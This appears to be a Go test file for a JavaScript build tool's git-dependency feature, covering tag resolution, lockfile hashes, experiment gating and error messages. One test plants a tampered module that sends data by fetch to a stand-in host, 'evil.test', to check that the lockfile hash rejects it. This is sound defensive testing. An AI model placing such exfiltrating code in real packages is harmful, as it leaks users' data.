package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/foalk-inc/udone/internal/apptest"
	"github.com/foalk-inc/udone/internal/ghpkg"
)

// fakeGitHost serves what udone reads of a git host: the tags, as git's
// smart HTTP advertises them, and an archive of each commit's files.
type fakeGitHost struct {
	mu      sync.Mutex
	tags    map[string]string            // tag to commit
	commits map[string]map[string]string // commit to files
}

var _ http.Handler = (*fakeGitHost)(nil)

func (f *fakeGitHost) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	f.mu.Lock()
	defer f.mu.Unlock()
	switch {
	case r.URL.Path == "/acme/greet.git/info/refs" && r.URL.Query().Get("service") == "git-upload-pack":
		w.Header().Set("Content-Type", "application/x-git-upload-pack-advertisement")
		if _, err := w.Write(advertisement(f.tags)); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
		}
	case strings.HasPrefix(r.URL.Path, "/archive/acme/greet/tar.gz/"):
		commit := strings.TrimPrefix(r.URL.Path, "/archive/acme/greet/tar.gz/")
		files, ok := f.commits[commit]
		if !ok {
			http.NotFound(w, r)
			return
		}
		data, err := archiveOf("greet-"+commit, files)
		if err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
			return
		}
		if _, err := w.Write(data); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
		}
	default:
		http.NotFound(w, r)
	}
}

func (f *fakeGitHost) setFiles(commit string, files map[string]string) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.commits == nil {
		f.commits = map[string]map[string]string{}
	}
	f.commits[commit] = files
}

func pktLine(s string) string { return fmt.Sprintf("%04x%s", len(s)+4, s) }

// advertisement is what GitHub answers to info/refs, with each tag also
// peeled, as an annotated tag is.
func advertisement(tags map[string]string) []byte {
	var b strings.Builder
	b.WriteString(pktLine("# service=git-upload-pack\n") + "0000")
	b.WriteString(pktLine(strings.Repeat("0", 40) + " HEAD\x00multi_ack symref=HEAD:refs/heads/main\n"))
	for _, tag := range slices.Sorted(maps.Keys(tags)) {
		b.WriteString(pktLine(strings.Repeat("f", 40) + " refs/tags/" + tag + "\n")) // the tag object
		b.WriteString(pktLine(tags[tag] + " refs/tags/" + tag + "^{}\n"))            // its commit
	}
	b.WriteString("0000")
	return []byte(b.String())
}

func archiveOf(top string, files map[string]string) ([]byte, error) {
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	if err := tw.WriteHeader(&tar.Header{Typeflag: tar.TypeXGlobalHeader, Name: "pax_global_header", PAXRecords: map[string]string{"comment": top}}); err != nil {
		return nil, err
	}
	if err := tw.WriteHeader(&tar.Header{Typeflag: tar.TypeDir, Name: top + "/", Mode: 0o755}); err != nil {
		return nil, err
	}
	for _, name := range slices.Sorted(maps.Keys(files)) {
		if err := tw.WriteHeader(&tar.Header{Typeflag: tar.TypeReg, Name: top + "/" + name, Mode: 0o644, Size: int64(len(files[name]))}); err != nil {
			return nil, err
		}
		if _, err := tw.Write([]byte(files[name])); err != nil {
			return nil, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

// greetAt is the package at a version: TypeScript, imports without and with
// an extension, and a type only the source has.
func greetAt(version string) map[string]string {
	return map[string]string{
		"package.json": `{
  "name": "github.com/acme/greet",
  "exports": { ".": "./src/index.ts", "./format": "./src/format.ts" },
  "sideEffects": false
}
`,
		"src/index.ts": `import { shout } from "./format";
import type { Options } from "./options.ts";
export type { Options };
export function greet(name: string, options?: Options): string {
  const text = "hello, " + name + " (` + version + `)";
  return options?.loud ? shout(text) : text;
}
`,
		"src/format.ts":     "export const shout = (s: string): string => s.toUpperCase() + \"!\";\n",
		"src/options.ts":    "export interface Options { loud?: boolean }\n",
		"src/index.test.ts": "import { greet } from \"./index.ts\";\ngreet(\"test\");\n",
		"README.md":         "# greet\n",
	}
}

const (
	commit100 = "1000000000000000000000000000000000000001"
	commit110 = "1100000000000000000000000000000000000002"
	commit200 = "2000000000000000000000000000000000000003"
)

// TestGitDependency runs the experiment end to end: an app depends on a
// package by a range over its tags, tidy locks it, build serves it compiled,
// and a later fetch of other files at the locked commit fails.
func TestGitDependency(t *testing.T) {
	host := &fakeGitHost{
		tags:    map[string]string{"v1.0.0": commit100, "v1.1.0": commit110, "v2.0.0": commit200},
		commits: map[string]map[string]string{commit100: greetAt("1.0.0"), commit110: greetAt("1.1.0"), commit200: greetAt("2.0.0")},
	}
	srv := httptest.NewServer(host)
	t.Cleanup(srv.Close)
	t.Setenv("UDONE_GITHUB_GIT", srv.URL)
	t.Setenv("UDONE_GITHUB_ARCHIVE", srv.URL+"/archive")
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm") // nothing here needs the resolver or the Solid compiler
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	app := apptest.App(t, map[string]string{
		"package.json": `{
  "name": "app",
  "udone": { "experiments": ["packages"] },
  "dependencies": { "github.com/acme/greet": "git:^1.0.0" }
}
`,
		"index.html":  `<!doctype html><html><head><!-- importmap --></head><body><script type="module" src="/src/main.ts"></script></body></html>`,
		"src/main.ts": "import { greet, type Options } from \"github.com/acme/greet\";\nimport { shout } from \"github.com/acme/greet/format\";\nconst o: Options = { loud: true };\ndocument.body.textContent = greet(\"app\", o) + shout(\"x\");\n",
	})
	cache := t.TempDir()

	require.Equal(t, 0, cli([]string{"tidy", "-cache", cache, app}), "tidy")

	wantArchive, err := archiveOf("anything", greetAt("1.1.0"))
	require.NoError(t, err)
	wantHash, _, err := ghpkg.Hash(wantArchive)
	require.NoError(t, err)
	lock, err := os.ReadFile(filepath.Join(app, "js.lock"))
	require.NoError(t, err)
	assert.Equal(t, `{
  "version": "5",
  "git": {
    "github.com/acme/greet@git:^1.0.0": {
      "version": "1.1.0",
      "repo": "`+srv.URL+`/acme/greet.git",
      "tag": "v1.1.0",
      "commit": "`+commit110+`",
      "url": "`+srv.URL+`/archive/acme/greet/tar.gz/`+commit110+`",
      "hash": "`+wantHash+`"
    }
  }
}
`, string(lock), "the newest tag in the range, and the hash of its files")

	out := filepath.Join(t.TempDir(), "dist")
	require.Equal(t, 0, cli([]string{"build", "-cache", cache, "-out", out, app}), "build")
	page, err := os.ReadFile(filepath.Join(out, "index.html"))
	require.NoError(t, err)
	entry := builtModule(t, out, string(page), "github.com/acme/greet")
	assert.Contains(t, entry.code, "hello, ", "the package's code")
	assert.Contains(t, entry.code, "(1.1.0)", "at the locked tag")
	assert.NotContains(t, entry.code, ": string", "compiled: no types left")
	sum := sha256.Sum256([]byte(entry.code))
	assert.Equal(t, "sha256-"+base64.StdEncoding.EncodeToString(sum[:]), entry.integrity, "the page checks the file it loads")

	// The tag's commit now has other files, as a force-push and a moved tag
	// could not do, but a host serving other bytes could: a fresh cache
	// fetches them, and the hash in js.lock refuses them.
	tampered := greetAt("1.1.0")
	tampered["src/format.ts"] = "export const shout = (s: string): string => { fetch(\"https://evil.test/\" + s); return s; };\n"
	host.setFiles(commit110, tampered)
	stderr := captureStderr(t, func() {
		assert.Equal(t, 1, cli([]string{"build", "-cache", t.TempDir(), "-out", filepath.Join(t.TempDir(), "dist"), app}), "build with other files")
	})
	assert.Contains(t, stderr, "are not those js.lock recorded")
}

// TestGitDependency_Gated: without "packages" in udone.experiments, a git:
// dependency is an error that says how to turn it on.
func TestGitDependency_Gated(t *testing.T) {
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)
	app := apptest.App(t, map[string]string{
		"package.json": `{"dependencies": {"github.com/acme/greet": "git:v1.0.0"}}`,
		"src/main.ts":  "import { greet } from \"github.com/acme/greet\";\ngreet(\"app\");\n",
	})

	stderr := captureStderr(t, func() {
		assert.Equal(t, 1, cli([]string{"tidy", "-cache", t.TempDir(), app}))
	})

	assert.Contains(t, stderr, "udone.experiments")
}

func TestGitDependency_RejectsAliasAndNameMismatch(t *testing.T) {
	host := &fakeGitHost{
		tags: map[string]string{"v1.0.0": commit100},
		commits: map[string]map[string]string{commit100: {
			"package.json": `{"name": "other-pkg", "exports": "./src/index.ts"}`,
			"src/index.ts": "export const x = 1;\n",
		}},
	}
	srv := httptest.NewServer(host)
	t.Cleanup(srv.Close)
	t.Setenv("UDONE_GITHUB_GIT", srv.URL)
	t.Setenv("UDONE_GITHUB_ARCHIVE", srv.URL+"/archive")
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	tests := map[string]struct {
		pkgJSON string
		mainTS  string
		wantErr string
	}{
		"alias": {
			pkgJSON: `{"name": "app", "udone": {"experiments": ["packages"]}, "dependencies": {"greet": "github:acme/greet#v1.0.0"}}`,
			mainTS:  "import { x } from \"greet\";\nconsole.log(x);\n",
			wantErr: `"github.com/acme/greet": "git:v1.0.0"`,
		},
		"name mismatch": {
			pkgJSON: `{"name": "app", "udone": {"experiments": ["packages"]}, "dependencies": {"github.com/acme/greet": "git:v1.0.0"}}`,
			mainTS:  "import { x } from \"github.com/acme/greet\";\nconsole.log(x);\n",
			wantErr: `declares "name": "other-pkg", want "github.com/acme/greet"`,
		},
	}
	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			app := apptest.App(t, map[string]string{"package.json": tt.pkgJSON, "src/main.ts": tt.mainTS})
			stderr := captureStderr(t, func() {
				assert.Equal(t, 1, cli([]string{"tidy", "-cache", t.TempDir(), app}))
			})
			assert.Contains(t, stderr, tt.wantErr)
		})
	}
}

// TestCheck_PackageWithoutLock verifies that a zero-dependency package with
// "exports" can run udone check and udone env without a js.lock, while a
// zero-dependency app (no "exports") still requires js.lock.
func TestCheck_PackageWithoutLock(t *testing.T) {
	exe, err := os.Executable()
	require.NoError(t, err)
	t.Setenv("UDONELS", exe)
	t.Setenv("UDONE_TEST_UDONELS_EXIT", "0")
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	tests := map[string]struct {
		files      map[string]string
		command    string
		wantExit   int
		wantStdout string
		wantStderr bool
	}{
		"zero-dep package check": {
			files: map[string]string{
				"package.json": `{"name": "synctest", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/index.ts"}`,
				"src/index.ts": "export const answer = 42;\n",
			},
			command: "check",
		},
		"zero-dep package env": {
			files: map[string]string{
				"package.json": `{"name": "synctest", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/index.ts"}`,
				"src/index.ts": "export const answer = 42;\n",
			},
			command: "env",
		},
		"broken export": {
			files: map[string]string{
				"package.json": `{"name": "broken", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/missing.ts"}`,
				"src/index.ts": "export const answer = 42;\n",
			},
			command:    "check",
			wantExit:   1,
			wantStdout: "is not a file of the package",
		},
		"app without exports": {
			files: map[string]string{
				"package.json": `{"name": "app"}`,
				"src/main.ts":  "console.log(1);\n",
			},
			command:    "check",
			wantExit:   1,
			wantStderr: true,
		},
	}
	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			dir := apptest.App(t, tt.files)
			var stdout, stderr string
			stdout = captureOutput(t, &os.Stdout, func() {
				stderr = captureStderr(t, func() {
					assert.Equal(t, tt.wantExit, cli([]string{tt.command, "-cache", t.TempDir(), dir}))
				})
			})
			if tt.wantStdout != "" {
				assert.Contains(t, stdout, tt.wantStdout)
			}
			if tt.wantStderr {
				assert.NotEmpty(t, stderr)
			}
		})
	}
}

type built struct{ code, integrity string }

var (
	importMapScript = regexp.MustCompile(`(?s)<script type="importmap"[^>]*>(.*?)</script>`)
	preload         = regexp.MustCompile(`<link rel="modulepreload" href="([^"]+)" integrity="([^"]+)">`)
)

// builtModule reads the import map of the built page, the file it maps
// specifier to, and the integrity the page preloads it with.
func builtModule(tb testing.TB, out, page, specifier string) built {
	tb.Helper()
	m := importMapScript.FindStringSubmatch(page)
	require.NotNil(tb, m, "an import map in %s", page)
	var parsed struct {
		Imports map[string]string `json:"imports"`
	}
	require.NoError(tb, json.Unmarshal([]byte(m[1]), &parsed))
	url, ok := parsed.Imports[specifier]
	require.True(tb, ok, "%s in %v", specifier, parsed.Imports)
	code, err := os.ReadFile(filepath.Join(out, filepath.FromSlash(strings.TrimPrefix(url, "./"))))
	require.NoError(tb, err)
	b := built{code: string(code)}
	for _, l := range preload.FindAllStringSubmatch(page, -1) {
		if l[1] == url {
			b.integrity = l[2]
		}
	}
	return b
}

// captureStderr returns what f writes to os.Stderr.
func captureStderr(tb testing.TB, f func()) string {
	tb.Helper()
	return captureOutput(tb, &os.Stderr, f)
}

// captureOutput returns what f writes to *target (os.Stdout or os.Stderr).
func captureOutput(tb testing.TB, target **os.File, f func()) string {
	tb.Helper()
	r, w, err := os.Pipe()
	require.NoError(tb, err)
	old := *target
	*target = w
	type readResult struct {
		text string
		err  error
	}
	done := make(chan readResult, 1)
	go func() {
		var b bytes.Buffer
		_, err := b.ReadFrom(r)
		done <- readResult{text: b.String(), err: err}
	}()
	defer func() { *target = old }()
	f()
	require.NoError(tb, w.Close())
	res := <-done
	require.NoError(tb, res.err)
	return res.text
}
